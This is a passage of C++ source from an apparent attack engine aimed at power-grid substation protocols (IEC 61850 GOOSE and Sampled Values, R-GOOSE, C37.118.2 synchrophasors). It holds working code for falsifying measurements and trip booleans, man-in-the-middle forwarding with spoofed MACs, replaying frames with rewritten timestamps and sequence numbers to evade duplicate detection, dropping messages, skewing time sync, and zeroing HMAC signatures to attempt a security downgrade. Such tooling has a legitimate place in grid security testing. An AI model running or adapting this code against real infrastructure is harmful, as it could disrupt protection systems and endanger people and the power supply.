    const std::vector<uint8_t> &apdu, uint8_t tag,
    const uint8_t *newVal, size_t newValLen)
{
    const uint8_t *src = apdu.data();
    size_t srcLen = apdu.size();
    if (srcLen < 2 || !newVal) return apdu;

    // ── BER length encoding helpers ───────────────────────────
    auto berLenBytes = [](size_t v) -> std::vector<uint8_t> {
        if (v <= 127) return { (uint8_t)v };
        if (v <= 255) return { 0x81, (uint8_t)v };
        return { 0x82, (uint8_t)(v>>8), (uint8_t)(v&0xFF) };
    };
    auto berLenSize = [](size_t v) -> size_t {
        return (v <= 127) ? 1 : (v <= 255) ? 2 : 3;
    };
    auto skipBerLen = [](const uint8_t *p, size_t &idx) -> size_t {
        if ((p[idx] & 0x80) == 0) return p[idx++];
        if (p[idx] == 0x81) { ++idx; return p[idx++]; }
        if (p[idx] == 0x82) { ++idx; size_t h=p[idx++]; return (h<<8)|p[idx++]; }
        ++idx; return 0;
    };

    // ── Find target TLV ──────────────────────────────────────
    // outer container is at [0]: tag=0x61 or 0x60, then length, then inner TLVs
    size_t outerTagOff = 0;
    size_t idx = 1;
    size_t outerValLen = skipBerLen(src, idx);
    size_t innerStart = idx;

    // Scan inner TLVs for target tag
    size_t curIdx = innerStart;
    size_t oldTagOff = 0, oldLenStart = 0, oldValOff = 0, oldValLen = 0;
    bool found = false;

    while (curIdx < srcLen) {
        uint8_t t = src[curIdx];
        size_t lenOff = curIdx + 1;
        size_t tempIdx = lenOff;
        size_t vl = skipBerLen(src, tempIdx);
        if (tempIdx + vl > srcLen) break;
        if (t == tag) {
            oldTagOff  = curIdx;
            oldLenStart = lenOff;
            oldValOff  = tempIdx;
            oldValLen  = vl;
            found = true;
            break;
        }
        curIdx = tempIdx + vl;
    }
    if (!found) return apdu;  // tag not present — return unchanged

    // ── Calculate size delta ──────────────────────────────────
    size_t oldLenBytes = berLenSize(oldValLen);
    size_t newLenBytes = berLenSize(newValLen);
    int64_t delta = (int64_t)newValLen + (int64_t)newLenBytes
                  - (int64_t)oldValLen - (int64_t)oldLenBytes;

    // ── Build result ──────────────────────────────────────────
    std::vector<uint8_t> out;
    out.reserve(srcLen + delta);

    // 1. Outer tag
    out.push_back(src[outerTagOff]);  // 0x61 or 0x60

    // 2. Updated outer length
    size_t newOuterValLen = (size_t)((int64_t)outerValLen + delta);
    auto newOuterLenVec = berLenBytes(newOuterValLen);
    out.insert(out.end(), newOuterLenVec.begin(), newOuterLenVec.end());

    // 3. Inner bytes before target TLV
    out.insert(out.end(), src + innerStart, src + oldTagOff);

    // 4. New TLV: tag + new length + new value
    out.push_back(tag);
    auto newLenVec = berLenBytes(newValLen);
    out.insert(out.end(), newLenVec.begin(), newLenVec.end());
    out.insert(out.end(), newVal, newVal + newValLen);

    // 5. Remaining bytes after old TLV
    size_t oldTlvEnd = oldValOff + oldValLen;
    out.insert(out.end(), src + oldTlvEnd, src + srcLen);

    return out;
}

// 02 – Data Manipulation
// Intensity controls probability of mutating each frame (intensity=50 → mutate 50% of frames)
std::vector<uint8_t> AttackEngine::processDataManip(const uint8_t *d, size_t n,
                                                      const FrameHdr &h) {
    // Skip mutation based on intensity (lower intensity = fewer frames mutated)
    if ((int)(fastRand() % 100) >= m_params.intensityPct)
        return std::vector<uint8_t>(d, d + n);  // pass through unchanged

    // ── C37.118.2 DATA frame path ─────────────────────────────────────────
    // Targets FREQ (mHz deviation) and DFREQ (ROCOF×100) fields.
    // Both V2 and V3 use int16 for these when FORMAT bit 3 = 0 (default).
    // For single-PMU streams with no phasors (simplified target),
    // FREQ sits right after STAT (V2) or STAT+TIMEQUALITY (V3).
    if (isC37Proto(m_cfg.type) && n >= 22 && d[0] == 0xAA) {
        // Only mutate DATA frames (V2=0x01, V3=0x83)
        if (d[1] != 0x01 && d[1] != 0x83)
            return std::vector<uint8_t>(d, d + n);

        std::vector<uint8_t> frame(d, d + n);
        uint8_t *f = frame.data();
        size_t freqOff = c37FreqOffset(d);
        if (freqOff + 4 > n - 2) return frame;  // safety: need FREQ+DFREQ before CHK

        int16_t freq  = (int16_t)(((uint16_t)f[freqOff]   << 8) | f[freqOff+1]);
        int16_t dfreq = (int16_t)(((uint16_t)f[freqOff+2] << 8) | f[freqOff+3]);

        // svManipType reused for C37 FREQ/DFREQ:
        // 0=Scale, 1=+Offset, 2=ForceZero, 3=ForceMax, 4=Negate, 5=Noise±100mHz
        // 6=Step(FREQ=svStepMagnitude mHz), 7=Ramp(toward svRampEndValue),
        // 8=Sine(FREQ oscillates at svSineFreqHz amplitude svSineAmplitude)
        {
            int64_t nowUs2 = std::chrono::duration_cast<std::chrono::microseconds>(
                std::chrono::system_clock::now().time_since_epoch()).count();
            float tSec2 = (float)((nowUs2 - m_startUs) / 1000000.0);
            switch (m_params.svManipType) {
                case 0: freq  = (int16_t)((float)freq  * m_params.svScaleFactor);
                        dfreq = (int16_t)((float)dfreq * m_params.svScaleFactor); break;
                case 1: freq  = (int16_t)((float)freq  + m_params.svOffset);
                        dfreq = (int16_t)((float)dfreq + m_params.svOffset * 0.1f); break;
                case 2: freq  = 0; dfreq = 0; break;
                case 3: freq  = 32767; dfreq = 32767; break;
                case 4: freq  = -freq; dfreq = -dfreq; break;
                case 6: freq  = (int16_t)m_params.svStepMagnitude; break; // Step: force to fixed mHz deviation
                case 7: { // Ramp: freq slides from 0 toward svRampEndValue over svRampDurationMs
                    float rampF = (m_params.svRampDurationMs > 0)
                        ? std::min(1.0f, (tSec2 * 1000.0f) / (float)m_params.svRampDurationMs) : 1.0f;
                    freq  = (int16_t)(m_params.svRampEndValue * rampF);
                    dfreq = (int16_t)(m_params.svRampEndValue / (float)(m_params.svRampDurationMs > 0 ? m_params.svRampDurationMs : 1) * 1000.0f);
                    break;
                }
                case 8: { // Sine: FREQ oscillates (simulates hunting/oscillation)
                    float phaseRad = m_params.svSinePhaseShift * 3.14159f / 180.0f;
                    freq  = (int16_t)(m_params.svSineAmplitude *
                        std::sin(2.0f * 3.14159f * m_params.svSineFreqHz * tSec2 + phaseRad) * 1000.0f);
                    dfreq = (int16_t)(m_params.svSineAmplitude * m_params.svSineFreqHz *
                        2.0f * 3.14159f * std::cos(2.0f * 3.14159f * m_params.svSineFreqHz * tSec2 + phaseRad) * 100.0f);
                    break;
                }
                default: freq += (int16_t)((int)(fastRand() % 201) - 100); break; // Noise
            }
        }
        f[freqOff]   = (freq  >> 8) & 0xFF; f[freqOff+1]   = freq  & 0xFF;
        f[freqOff+2] = (dfreq >> 8) & 0xFF; f[freqOff+3] = dfreq & 0xFF;

        // Recalculate CRC-CCITT
        uint16_t crc = crc16_ccitt(f, n - 2);
        f[n-2] = (crc >> 8) & 0xFF; f[n-1] = crc & 0xFF;
        ++m_modified;
        return frame;
    }

    const uint8_t *apdu = d + h.apduOff;
    size_t apduLen = n - h.apduOff;

    if (h.ethertype == 0x88B8) {
        // ── GOOSE boolean manipulation ─────────────────────────
        // gooseManipField: 0=1stBOOL, 1=2ndBOOL, 2=AllBOOLs, 3=CustomIndex
        // gooseFlipMode:   0=Toggle, 1=ForceTRUE(0xFF), 2=ForceFALSE(0x00)
        std::vector<uint8_t> out(apdu, apdu + apduLen);
        bool anyMutated = false;
        if (apduLen >= 2 && apdu[0] == 0x61) {
            size_t inner = 1;
            ber_decode_length(apdu, inner);
            size_t abLen = 0;
            int abOff = findTlv(apdu, apduLen, inner, 0xAB, abLen);
            if (abOff >= 0) {
                int count = 0;
                size_t j = (size_t)abOff;
                size_t end = (size_t)abOff + abLen;
                while (j + 2 <= end) {
                    uint8_t dt = apdu[j++];
                    size_t dLen = ber_decode_length(apdu, j);
                    if (j + dLen > apduLen) break;  // bounds guard

                    if (dt == 0x83 && dLen == 1) {
                        // ── Boolean flip ──────────────────────────
                        bool doFlip = false;
                        switch (m_params.gooseManipField) {
                            case 0: doFlip = (count == 0); break;
                            case 1: doFlip = (count == 1); break;
                            case 2: doFlip = true;          break;
                            case 3: doFlip = (count == m_params.flipBitIndex); break;
                        }
                        if (doFlip) {
                            switch (m_params.gooseFlipMode) {
                                case 0: out[j] = (apdu[j] == 0x00) ? 0xFF : 0x00; break; // Toggle
                                case 1: out[j] = 0xFF; break; // Force TRUE
                                case 2: out[j] = 0x00; break; // Force FALSE
                            }
                            anyMutated = true;
                        }
                        ++count;
                    } else if (m_params.gooseNumericMode > 0 &&
                               (dt == 0x86 || dt == 0x87) && dLen >= 1 && dLen <= 4) {
                        // ── Integer / Unsigned integer numeric step ──
                        int32_t val = (int32_t)readBE(apdu + j, dLen);
                        switch (m_params.gooseNumericMode) {
                            case 1: val += (int32_t)m_params.gooseStepSize; break;  // Increment
                            case 2: val -= (int32_t)m_params.gooseStepSize; break;  // Decrement
                            case 3: m_numericAccum += m_params.gooseStepSize;        // Ramp
                                    if (m_numericAccum > 1e9f) m_numericAccum = 0.0f; // overflow guard
                                    val = (int32_t)m_numericAccum; break;
                        }
                        writeBE(out.data() + j, (uint32_t)val, dLen);
                        anyMutated = true;
                    } else if (m_params.gooseNumericMode > 0 && dt == 0x88 && dLen == 5) {
                        // ── Float32 (IEC 61850 FLOAT32: byte[0]=0x08, bytes[1-4]=IEEE754) ──
                        float val = be_to_float(apdu + j + 1);
                        switch (m_params.gooseNumericMode) {
                            case 1: val += m_params.gooseStepSize; break;
                            case 2: val -= m_params.gooseStepSize; break;
                            case 3: m_numericAccum += m_params.gooseStepSize;
                                    if (m_numericAccum > 1e9f) m_numericAccum = 0.0f; // overflow guard
                                    val = m_numericAccum; break;
                        }
                        out[j] = 0x08;  // preserve exponent-width byte
                        float_to_be(out.data() + j + 1, val);
                        anyMutated = true;
                    }
                    j += dLen;
                }
            }
            // ── GOOSE extra field overrides ───────────────────────
            if (m_params.overrideTal) {
                size_t vLen = 0;
                int vOff = findTlv(apdu, apduLen, inner, 0x81, vLen);
                if (vOff >= 0 && vLen >= 1 && vLen <= 4)
                    writeBE(out.data() + vOff, m_params.talValueMs, vLen);
            }
            if (m_params.overrideConfRev) {
                size_t vLen = 0;
                int vOff = findTlv(apdu, apduLen, inner, 0x88, vLen);
                if (vOff >= 0 && vLen >= 1 && vLen <= 4)
                    writeBE(out.data() + vOff, m_params.confRevValue, vLen);
            }
            if (m_params.flipTestBit) {
                size_t vLen = 0;
                int vOff = findTlv(apdu, apduLen, inner, 0x87, vLen);
                if (vOff >= 0 && vLen == 1)
                    out[vOff] = (apdu[vOff] == 0x00) ? 0xFF : 0x00;
            }
        }
        if (anyMutated || m_params.overrideTal || m_params.overrideConfRev ||
            m_params.flipTestBit || m_params.flipSimulationBit)
            ++m_modified;
        auto rebuilt = rebuildFrame(d, n, h, out);
        // Simulation bit = MSB of AppID byte 0 in IEC 61850 header (Ed.2 §8.1.3.2)
        if (m_params.flipSimulationBit && rebuilt.size() > h.iecHdrOff)
            rebuilt[h.iecHdrOff] ^= 0x80;

        // ── SPDU (L3 R-GOOSE/R-SV): update length fields after APDU resize ──────
        // SPDU layout: header(38 bytes) + APDU → update spduLen[6-9], payLen[28-31], apduLen[36-37]
        if (h.isSpdu && rebuilt.size() >= 38) {
            uint32_t newApduLen  = (uint32_t)(out.size());
            uint32_t newSpduLen  = (uint32_t)rebuilt.size();  // total
            uint32_t newPayLen   = 6 + newApduLen;            // payloadType(1)+sim(1)+appID(2)+apduLen(2)+APDU
            // spduLen at [6-9]
            rebuilt[6]  = (newSpduLen>>24)&0xFF; rebuilt[7]  = (newSpduLen>>16)&0xFF;
            rebuilt[8]  = (newSpduLen>>8)&0xFF;  rebuilt[9]  =  newSpduLen&0xFF;
            // payLen at [28-31]
            rebuilt[28] = (newPayLen>>24)&0xFF;  rebuilt[29] = (newPayLen>>16)&0xFF;
            rebuilt[30] = (newPayLen>>8)&0xFF;   rebuilt[31] =  newPayLen&0xFF;
            // apduLen at [36-37]
            rebuilt[36] = (uint8_t)(newApduLen>>8); rebuilt[37] = (uint8_t)(newApduLen&0xFF);
            // Re-append Signature TLV (stripped by rebuildFrame) and correct spduLen
            // IEC 61850-90-5: last 2 bytes = 0x85 0x00 (empty Signature, no-security mode)
            rebuilt.push_back(0x85); rebuilt.push_back(0x00);
            uint32_t correctedSpduLen = (uint32_t)(rebuilt.size() - 6);
            rebuilt[6] = (correctedSpduLen>>24)&0xFF; rebuilt[7] = (correctedSpduLen>>16)&0xFF;
            rebuilt[8] = (correctedSpduLen>> 8)&0xFF; rebuilt[9] =  correctedSpduLen     &0xFF;
        }

        // ── GOOSE_HMAC (IEC 62351-6): zero HMAC signature → downgrade attempt ───
        // After APDU modification the existing HMAC is invalid. Append 32 zero bytes:
        // some IEDs in "permissive" mode accept zero-HMAC as unsigned (security disabled).
        if (m_cfg.type == "GOOSE_HMAC") {
            rebuilt.resize(rebuilt.size() + 32, 0x00);
            // Update IEC 61850 PDU length to include the zeroed HMAC tail
            if (rebuilt.size() > h.iecHdrOff + 3) {
                uint16_t iecLen = (uint16_t)(rebuilt.size() - h.iecHdrOff - 4 + 8);
                rebuilt[h.iecHdrOff + 2] = (uint8_t)(iecLen >> 8);
                rebuilt[h.iecHdrOff + 3] = (uint8_t)(iecLen & 0xFF);
            }
        }
        // ── GOOSE_PQ (SHAKE256-CTR): zero the PQ signature trailer ──────────────
        // The original frame has a PQ MAC appended. We zero it out to attempt downgrade.
        // Length of PQ MAC varies; preserve original frame tail beyond the GOOSE APDU.
        if (m_cfg.type == "GOOSE_PQ" && n > h.apduOff + out.size()) {
            size_t trailLen = n - h.apduOff - out.size();
            rebuilt.resize(rebuilt.size() + trailLen, 0x00);
        }

        return rebuilt;
    } else {
        // ── SV channel manipulation ────────────────────────────
        std::vector<uint8_t> newApdu = mutateSvApdu(apdu, apduLen,
            false, 0, 0xFF, 1.0f);  // no timestamp skew; handle data below

        // High smpCnt injection — freeze subscriber
        if (m_params.svHighSmpCnt) {
            size_t idx2 = 1; ber_decode_length(apdu, idx2);
            size_t dummy2 = 0;
            int na2 = findTlv(apdu, apduLen, idx2, 0x80, dummy2);
            if (na2 >= 0) idx2 = (size_t)na2 + dummy2;
            size_t a2l2 = 0;
            int a2o2 = findTlv(apdu, apduLen, idx2, 0xA2, a2l2);
            if (a2o2 >= 0) {
                size_t al2 = 0;
                int ao2 = findTlv(apdu, apduLen, (size_t)a2o2, 0x30, al2);
                if (ao2 >= 0) {
                    size_t scl2 = 0;
                    int sco2 = findTlv(apdu, apduLen, (size_t)ao2, 0x82, scl2);
                    if (sco2 >= 0 && scl2 <= 4)
                        writeBE(newApdu.data() + sco2, 65535, scl2);
                }
            }
        }

        // Navigate to seqOfData (tag 0x87) for value manipulation
        if (apduLen >= 2 && apdu[0] == 0x60) {
            size_t idx = 1;
            ber_decode_length(apdu, idx);
            size_t dummy = 0;
            int noAsduOff = findTlv(apdu, apduLen, idx, 0x80, dummy);
            if (noAsduOff >= 0) idx = (size_t)noAsduOff + dummy;
            size_t a2Len = 0;
            int a2Off = findTlv(apdu, apduLen, idx, 0xA2, a2Len);
            if (a2Off >= 0) {
                size_t asduLen2 = 0;
                int asduOff = findTlv(apdu, apduLen, (size_t)a2Off, 0x30, asduLen2);
                if (asduOff >= 0) {
                    size_t dLen = 0;
                    int dOff = findTlv(apdu, apduLen, (size_t)asduOff, 0x87, dLen);
                    if (dOff >= 0) {
                        int startCh = (m_params.svChannel < 0) ? 0 : m_params.svChannel;
                        int endCh   = (m_params.svChannel < 0) ? 7 : m_params.svChannel;

                        // Phase swap pre-processing (swap channel pairs before manip)
                        // IEC 61850-9-2: 8 bytes/channel (float at offset 0, quality at offset 4)
                        std::vector<float> chVals(8);
                        for (int c = 0; c < 8 && (size_t)(c*8+8) <= dLen; ++c)
                            chVals[c] = be_to_float(apdu + dOff + c * 8);
                        switch (m_params.svPhaseSwap) {
                            case 1: std::swap(chVals[0], chVals[1]); std::swap(chVals[4], chVals[5]); break; // A↔B
                            case 2: std::swap(chVals[0], chVals[2]); std::swap(chVals[4], chVals[6]); break; // A↔C
                            case 3: std::swap(chVals[0], chVals[2]); std::swap(chVals[4], chVals[6]);         // Reverse
                                    // rotate: A stays, B stays, C→A, A→C (already done by swap)
                                    break;
                        }

                        // SV ramp state (linear interpolation over ramp duration)
                        // Uses wall-clock elapsed time since m_startUs (both system_clock epoch)
                        int64_t nowUs = std::chrono::duration_cast<std::chrono::microseconds>(
                            std::chrono::system_clock::now().time_since_epoch()).count();
                        float rampFrac = 1.0f;
                        if (m_params.svRampDurationMs > 0) {
                            float elapsedMs = (float)((nowUs - m_startUs) / 1000);
                            rampFrac = std::min(1.0f, elapsedMs / (float)m_params.svRampDurationMs);
                        }

                        for (int ch = startCh; ch <= endCh && (size_t)(ch * 8 + 8) <= dLen; ++ch) {
                            float f = chVals[ch];
                            // Phase angle offset for this channel (Ia=0°, Ib=-120°, Ic=+120°, same for V)
                            float phaseAngle = 0.0f;
                            if (ch == 1 || ch == 5) phaseAngle = -120.0f * 3.14159f / 180.0f;
                            if (ch == 2 || ch == 6) phaseAngle =  120.0f * 3.14159f / 180.0f;

                            switch (m_params.svManipType) {
                                case 0: f *= m_params.svScaleFactor; break;    // Scale×
                                case 1: f += m_params.svOffset; break;          // Add Offset
                                case 2: f = 0.0f; break;                        // Force Zero
                                case 3: f = 9999.0f; break;                     // Force Max
                                case 4: f = -f; break;                          // Negate
                                case 5: f += (float)((int)(fastRand() % 201) - 100); break; // Noise ±100
                                case 6: f = m_params.svStepMagnitude; break;   // Step to value
                                case 7: // Ramp: interpolate current → end over duration
                                    f = f + (m_params.svRampEndValue - f) * rampFrac;
                                    break;
                                case 8: { // Sine Override: f = Amp × sin(2π×freq×t + phase + channel_phase)
                                    float tSec = (float)((nowUs - m_startUs) / 1000000.0); // relative to start avoids float precision loss
                                    float phaseRad = m_params.svSinePhaseShift * 3.14159f / 180.0f;
                                    f = m_params.svSineAmplitude *
                                        std::sin(2.0f * 3.14159f * m_params.svSineFreqHz * tSec
                                                 + phaseRad + phaseAngle);
                                    break;
                                }
                                case 9: { // Phase Shift: treat f as phasor, rotate by svSinePhaseShift degrees
                                    // Simple rotation: use adjacent channel pair for quadrature
                                    // Approximate: just add offset to simulate shifted measurement
                                    float phaseRad = m_params.svSinePhaseShift * 3.14159f / 180.0f;
                                    f = f * std::cos(phaseRad);  // simplified single-channel rotation
                                    break;
                                }
                                case 10: { // Harmonic injection: add Nth harmonic
                                    int order = m_params.svHarmonicOrder;
                                    float tSec = (float)((nowUs - m_startUs) / 1000000.0); // relative to start
                                    // Phase angle for Nth harmonic: fundamental 120° spacing
                                    // becomes 120°/N spacing at harmonic frequency.
                                    float harmPhase = (order > 0) ? phaseAngle / (float)order : phaseAngle;
                                    // Base frequency: use svSineFreqHz (default 50 Hz; set 60 Hz for US/Canada)
                                    float baseHz = (m_params.svSineFreqHz > 0.0f) ? m_params.svSineFreqHz : 50.0f;
                                    float harmonic = std::abs(f) *  // % of channel's own amplitude
                                        (m_params.svHarmonicPct / 100.0f) *
                                        std::sin(2.0f * 3.14159f * baseHz * order * tSec + harmPhase);
                                    f += harmonic;
                                    break;
                                }
                                case 11: f += m_params.svOffset; break;         // DC Bias (same as +Offset)
                            }
                            float_to_be(newApdu.data() + dOff + ch * 8, f);
                        }
                    }
                }
            }
        }

        // ── SV ID override (overrideSvId flag + svIdOverride string) ─────────
        if (m_params.overrideSvId && !m_params.svIdOverride.isEmpty() &&
            apduLen >= 2 && apdu[0] == 0x60) {
            size_t idx3 = 1; ber_decode_length(apdu, idx3);
            size_t dummy3 = 0;
            int na3 = findTlv(apdu, apduLen, idx3, 0x80, dummy3);
            if (na3 >= 0) idx3 = (size_t)na3 + dummy3;
            size_t a2l3 = 0;
            int a2o3 = findTlv(apdu, apduLen, idx3, 0xA2, a2l3);
            if (a2o3 >= 0) {
                size_t asduL3 = 0;
                int asduO3 = findTlv(apdu, apduLen, (size_t)a2o3, 0x30, asduL3);
                if (asduO3 >= 0) {
                    size_t svIdL = 0;
                    int svIdO = findTlv(apdu, apduLen, (size_t)asduO3, 0x80, svIdL);
                    if (svIdO >= 0) {
                        // Overwrite in-place up to the original field length (pad/truncate)
                        QByteArray sidBytes = m_params.svIdOverride.toUtf8();
                        size_t copyLen = std::min(svIdL, (size_t)sidBytes.size());
                        std::memcpy(newApdu.data() + svIdO, sidBytes.constData(), copyLen);
                        if (copyLen < svIdL)
                            std::memset(newApdu.data() + svIdO + copyLen, 0, svIdL - copyLen);
                    }
                }
            }
        }

        ++m_modified;
        return rebuildFrame(d, n, h, newApdu);
    }
}

// 06 – Man-in-the-Middle
// Intensity controls mutation probability (same as DataManip)
std::vector<uint8_t> AttackEngine::processMITM(const uint8_t *d, size_t n,
                                                 const FrameHdr &h) {
    uint8_t newSrc[6];
    if (m_params.useSpoofMac) std::memcpy(newSrc, m_params.spoofMac, 6);
    else randMac(newSrc);

    // At lower intensity, forward unchanged with spoofed MAC only (no data mutation)
    bool mutateData = ((int)(fastRand() % 100) < m_params.intensityPct);

    const uint8_t *apdu = d + h.apduOff;
    size_t apduLen = n - h.apduOff;
    std::vector<uint8_t> newApdu;

    if (mutateData) {
        // Re-use processDataManip logic (it also increments m_modified)
        auto mutated = processDataManip(d, n, h);
        // Extract the new APDU from the mutated frame (processDataManip already counted +modified)
        if (mutated.size() > h.apduOff)
            newApdu.assign(mutated.begin() + h.apduOff, mutated.end());
        else
            newApdu.assign(apdu, apdu + apduLen);
    } else {
        newApdu.assign(apdu, apdu + apduLen);  // pass data unchanged
    }
    return rebuildFrame(d, n, h, newApdu, newSrc);
}

// ── Helper: freshen IEC 61850 8-byte timestamp in a frame ────────────────
// Finds tag 0x84 (8-byte UTC timestamp) in GOOSE/SV APDU and rewrites the
// 4-byte seconds field with current Unix epoch time, preserving subsecond
// fraction and quality byte. This prevents subscriber TAL-expiry rejection.
static void freshenTimestamp(std::vector<uint8_t> &frame, size_t apduOff) {
    if (frame.size() <= apduOff + 4) return;
    const uint8_t *apdu = frame.data() + apduOff;
    size_t apduLen = frame.size() - apduOff;

    // Search for tag 0x84 (8 bytes) in the APDU
    size_t idx = 1;
    if (apduLen < 2) return;
    // skip outer length (GOOSE 0x61 or SV 0x60)
    ber_decode_length(apdu, idx);

    size_t dummy = 0;
    // Scan linearly for tag 0x84
    while (idx < apduLen - 1) {
        uint8_t tag = apdu[idx++];
        size_t vlen = ber_decode_length(apdu, idx);
        if (tag == 0x84 && vlen == 8 && idx + 8 <= apduLen) {
            // Rewrite seconds (bytes 0-3 of value) with current Unix epoch time
            uint32_t nowSec = (uint32_t)(hires_timestamp_us() / 1000000LL);
            size_t base = apduOff + idx;
            frame[base+0] = (nowSec >> 24) & 0xFF;
            frame[base+1] = (nowSec >> 16) & 0xFF;
            frame[base+2] = (nowSec >>  8) & 0xFF;
            frame[base+3] =  nowSec        & 0xFF;
            // bytes 4-6: preserve sub-second fraction; byte 7: preserve quality
            return;
        }
        idx += vlen;
    }
}

// 05 – Replay Attack: buffer incoming frames, re-inject old ones
std::vector<uint8_t> AttackEngine::processReplay(const uint8_t *d, size_t n) {
    std::lock_guard<std::mutex> lk(m_replayMtx);
    // Cap replay buffer to prevent unbounded growth
    if ((int)m_replayBuf.size() >= 500)
        m_replayBuf.pop_front();
    m_replayBuf.push_back(std::vector<uint8_t>(d, d + n));

    if ((int)m_replayBuf.size() > m_params.replayDepth) {
        std::vector<uint8_t> toInject;
        // replayMode: 0=MostRecent, 1=Oldest, 2=Random
        switch (m_params.replayMode) {
            case 0: // Most Recent — inject the newest buffered frame
                toInject = m_replayBuf.back();
                m_replayBuf.pop_back();
                break;
            case 1: // Oldest First — FIFO
                toInject = m_replayBuf.front();
                m_replayBuf.pop_front();
                break;
            case 2: // Random
            default:
                int idx = (int)(fastRand() % m_replayBuf.size());
                toInject = m_replayBuf[idx];
                m_replayBuf.erase(m_replayBuf.begin() + idx);
                break;
        }

        // Freshen timestamp so subscriber doesn't reject due to TAL expiry (Phase 3.5)
        // Determine apduOff from the frame header
        FrameHdr rh;
        if (parseHdr(toInject.data(), toInject.size(), rh)) {
            freshenTimestamp(toInject, rh.apduOff);
            // Patch SPDU monotonic sequence number (bytes 10-13) to bypass PDC duplicate detection
            // SPDU has no trailing CRC; last 2 bytes are Signature TLV (0x85 0x00) — leave intact
            if (rh.isSpdu && toInject.size() >= 14) {
                uint32_t sn = ++m_replaySpduNum;
                toInject[10] = (sn>>24)&0xFF; toInject[11] = (sn>>16)&0xFF;
                toInject[12] = (sn>> 8)&0xFF; toInject[13] =  sn     &0xFF;
            }
        } else if (isC37Proto(m_cfg.type) && !toInject.empty() && toInject[0] == 0xAA) {
            // C37.118.2: SOC at bytes 6-9 — rewrite with current time
            if (toInject.size() >= 10) {
                uint32_t nowSec = (uint32_t)(hires_timestamp_us() / 1000000LL);
                toInject[6] = (nowSec>>24)&0xFF; toInject[7] = (nowSec>>16)&0xFF;
                toInject[8] = (nowSec>>8)&0xFF;  toInject[9] =  nowSec&0xFF;
                // Recalculate C37 CRC
                if (toInject.size() >= 4) {
                    uint16_t crc = crc16_ccitt(toInject.data(), toInject.size() - 2);
                    toInject[toInject.size()-2] = (crc>>8)&0xFF;
                    toInject[toInject.size()-1] =  crc&0xFF;
                }
            }
        }

        // Apply optional delay before re-injection
        if (m_params.replayDelayMs > 0)
            std::this_thread::sleep_for(std::chrono::milliseconds(m_params.replayDelayMs));
        inject(toInject.data(), toInject.size());
        ++m_injected;
    }
    // Forward current frame normally
    return std::vector<uint8_t>(d, d + n);
}

// 08 – Msg Suppression
std::vector<uint8_t> AttackEngine::processSuppression(const uint8_t *d, size_t n) {
    // dropMode: 0=Probabilistic, 1=EveryNth, 2=BurstDrop(5 drop / 5 pass)
    bool drop = false;
    int effectiveDrop = m_params.dropPct * m_params.intensityPct / 100;
    switch (m_params.dropMode) {
        case 0: // Probabilistic
            drop = ((int)(fastRand() % 100) < effectiveDrop);
            break;
        case 1: { // Every Nth frame
            int cnt = ++m_suppressNth;
            drop = (cnt % std::max(1, m_params.dropEveryN) == 0);
            break;
        }
        case 2: { // Burst: drop 5, pass 5
            int cnt = ++m_suppressBurst;
            drop = ((cnt % 10) < 5);
            break;
        }
    }
    if (drop) { ++m_dropped; return {}; }
    return std::vector<uint8_t>(d, d + n);
}

// 09 – Time Sync Attack
std::vector<uint8_t> AttackEngine::processTimeSyncAtk(const uint8_t *d, size_t n,
                                                        const FrameHdr &h) {
    // ── C37.118.2 path: modify SOC + time quality fields ─────────────────
    if (isC37Proto(m_cfg.type) && n >= 16 && d[0] == 0xAA) {
        std::vector<uint8_t> frame(d, d + n);
        uint8_t *f = frame.data();

        // SOC at bytes 6-9 (same offset in both V2 and V3)
        uint32_t origSOC = ((uint32_t)f[6]<<24)|((uint32_t)f[7]<<16)|
                           ((uint32_t)f[8]<<8)|f[9];
        int sign = (m_params.skewDirection == 1) ? -1 : 1;
        if (m_params.skewDirection == 2) sign = (fastRand() & 1) ? 1 : -1;
        uint32_t newSOC = (uint32_t)((int64_t)origSOC + sign * m_params.timeSkewSec);
        f[6]=(newSOC>>24)&0xFF; f[7]=(newSOC>>16)&0xFF;
        f[8]=(newSOC>>8)&0xFF;  f[9]=newSOC&0xFF;

        if (isC37v3(d)) {
            // V3 (2024): LEAP_BYTE at [10], FRACSEC at [11-13] (fraction only, no quality bits)
            // Set LEAP_BYTE bit 3 = 1 (reserved, but used to signal anomaly) — not meaningful
            // For clock failure simulation: corrupt TIMEQUALITY in DATA frame if present
            // TIMEQUALITY at [16-17] for V3 DATA frames
            if (d[1] == 0x83 && n >= 18) {
                // Set bit 15 = 0 (V3 native) and encode max uncertainty (0x0FFF = ~infinity)
                uint8_t tq_flag = m_params.clockFailureBit ? 0x0F : 0x07;
                f[16] = (tq_flag << 4) | 0x0F;  // multiplier=tq_flag, value=0x0FF
                f[17] = 0xFF;
            }
        } else {
            // V2 (2011): FRACSEC at [10-13] (bits 31-24 = MSG_TQ flags, bits 23-0 = fraction)
            // Set MSG_TQ bits 3-0 to 0xF (clock fault) or 0xB (within 10s)
            uint8_t msgTq = m_params.clockFailureBit ? 0x0F : 0x0B;
            // Preserve leap second bits (7:4), replace MSG_TQ (3:0)
            f[10] = (f[10] & 0xF0) | msgTq;
        }

        if (n >= 4) {
            uint16_t crc = crc16_ccitt(f, n - 2);
            f[n-2] = (crc>>8)&0xFF; f[n-1] = crc&0xFF;
        }
        ++m_modified;
        return frame;
    }

    const uint8_t *apdu = d + h.apduOff;
    size_t apduLen = n - h.apduOff;

    // skewDirection: 0=+Future, 1=-Past, 2=Random
    int skew = m_params.timeSkewSec;
    switch (m_params.skewDirection) {
        case 1: skew = -skew; break;
        case 2: skew = ((fastRand() & 1) ? skew : -skew); break;
    }

    // Build timeQuality byte: optionally set clockFailure bit (bit7)
    uint8_t tq = m_params.badTimeQuality;
    if (m_params.clockFailureBit) tq |= 0x80;

    std::vector<uint8_t> newApdu;
    if (h.ethertype == 0x88B8) {
        newApdu = mutateGooseApdu(apdu, apduLen,
            false, 0, true, skew, tq,
            false, 0, false, 0);
    } else {
        newApdu = mutateSvApdu(apdu, apduLen, true, skew, tq, 1.0f);
    }
    ++m_modified;
    return rebuildFrame(d, n, h, newApdu);
}

// 10 – Sequence Manipulation (GOOSE: stNum/sqNum; SV: smpCnt; C37: SOC/FRACSEC)
std::vector<uint8_t> AttackEngine::processSeqManip(const uint8_t *d, size_t n,
                                                     const FrameHdr &h) {
    // ── C37.118.2 path: manipulate SOC (≡stNum) and FRACSEC counter (≡sqNum) ─
    if (isC37Proto(m_cfg.type) && n >= 14 && d[0] == 0xAA) {
        if (d[1] != 0x01 && d[1] != 0x83)
            return std::vector<uint8_t>(d, d + n);
        std::vector<uint8_t> frame(d, d + n);
        uint8_t *f = frame.data();

        // SOC at bytes 6-9 (stNum equivalent)
